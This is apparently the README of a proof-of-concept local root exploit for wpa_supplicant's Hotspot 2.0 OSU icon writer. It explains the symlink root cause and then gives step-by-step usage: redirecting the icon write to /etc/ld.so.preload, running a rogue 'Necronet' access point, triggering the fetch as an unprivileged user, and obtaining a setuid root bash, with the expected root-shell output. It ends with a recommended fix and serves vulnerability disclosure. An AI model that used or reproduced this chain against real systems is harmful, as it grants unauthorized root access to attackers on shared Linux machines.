# LPE wpa_supplicant HS 2.0 OSU icon to root

## Summary

A local user in the `netdev` group can configure the HS 2.0 OSU icon path.
`wpa_supplicant` daemon then writes attacker-controlled data (the icon) through
a symlink in the configured `osu_dir` to an arbitrary location. By pointing the
HS 2.0 OSU icon path at `/etc/ld.so.preload`, the user can preload any function.
The next setuid-root binary then loads the attacker's shared object as root.

This is **not** CVE-2025-9615. That CVE is the NetworkManager `pac_file` -> EAP-FAST PAC writer sink.
The public Debian `SaveConfig` bug (Ubuntu 2163513 / Debian 1148985) is also a different path.

Accompanying blog post is on github pages.


## Root cause

`wpa_supplicant` exposes the global `osu_dir` setting to the `netdev` group.
`hs20_process_icon_binary_file()` opens the path with `fopen(..., "wb")` without the `O_NOFOLLOW` flag,
meaning it will blindly follow a symlink. It then copies the file mode of `osu_dir` onto the written file.
If `osu_dir` is user-owned, we can create a symlink to `/etc/ld.so.preload`. 
The root daemon will write the AP-controlled icon into that file and preload any function we want.


## Exploit chain

```text
unprivileged netdev user
  -> wpa_cli SET osu_dir /tmp/.osu/osu
  -> pre-create /tmp/.osu/osu/osu-icon-1.png -> /etc/ld.so.preload
  -> associate to Necronet HS 2.0 AP
  -> wpa_cli FETCH_OSU no-scan
       -> AP sends OSU provider list + icon bytes "/tmp/.osu/evil.so\n"
       -> root wpa_supplicant fopen() follows the symlink
       -> /etc/ld.so.preload = "/tmp/.osu/evil.so"
  -> run any setuid-root binary (sudo/passwd/pkexec/mount/...)
       -> ld.so reads /etc/ld.so.preload
       -> constructor in evil.so runs with euid 0
       -> copy /bin/bash to /var/tmp/bash
       -> chown root:root, chmod 04755
  -> /var/tmp/bash -p
       -> root shell for any local user
```


## Usage

### 1. Build the payload

Build on the victim or on a machine with the same architecture/libc:

```sh
cd exploit
./build.sh
```

This creates `evil.so`. Copy `evil.so` to the victim path expected by the AP
(default `/tmp/.osu/evil.so`) if building elsewhere.

### 2. Start the Necronet AP

On the attacker computer, with a Wi-Fi adapter in AP mode, run:

```sh
sudo PAYLOAD_PATH=/tmp/.osu/evil.so ./necronet.sh wlan0
```

Defaults: SSID `necronet`, channel 1.  
`PAYLOAD_PATH` must match the path of the shared object on the victim. `necronet.sh` uses `exploit/hostapd`; place the HS 2.0-enabled binary
there, or set `HOSTAPD=/path/to/hostapd`. If you don't have the hostapd binary, build it yourself with the `CONFIG_HS20=y CONFIG_INTERWORKING=y` flags.

The AP script serves this icon content:

```text
/tmp/.osu/evil.so
```

### 3. Connect the victim

On the victim, associate the Wi-Fi interface to `necronet`

```sh
nmcli device disconnect wlan0
nmcli device wifi connect necronet
```

or use `wpa_supplicant`/`wpa_cli` directly. The interface must end in
`wpa_state=COMPLETED`. The trigger also requires the associated SSID to be
`necronet`; it refuses to run `FETCH_OSU` against a different network (this can be changed).

### 4. Trigger as the unprivileged user

```sh
cd exploit
./trigger.sh wlan1
```

Expected result:

```text
[+] osu_dir accepted
[+] FETCH_OSU started
[+] /etc/ld.so.preload written
    /tmp/.osu/evil.so
[*] loading payload through /usr/bin/sudo
[+] root shell: /var/tmp/bash -p
uid=0(root) gid=0(root) groups=...
root shell: /var/tmp/bash -p
```

If `/etc/ld.so.preload` already exists, the trigger refuses to overwrite it
unless `FORCE=1` is set.


## Caveats

- The payload checks `statvfs()` and skips target filesystems mounted `nosuid`
  or `noexec`. It prefers `/var/tmp/bash` and falls back to `/tmp/bash` only
  when `/tmp` honors setuid; `/tmp` is a `nosuid` tmpfs on many systems. If
  neither target is usable, no SUID shell is created. The payload replaces any
  existing file at the chosen path.
- The AP script uses an open HS 2.0 BSS. The hostapd has a test-only
  open-BSS validation guard; production HS 2.0 APs normally use WPA2-Enterprise.
- The victim must associate to the AP and must have a `netdev`-accessible
  wpa_supplicant control socket.


## Recommended fix

The daemon should open OSU icon files with `O_NOFOLLOW` (and `O_EXCL` for new
files), reject symlinks, and avoid copying attacker-controlled directory modes.
The `osu_dir` setting should be restricted to a trusted, root-owned directory or
removed from the `netdev` control surface.

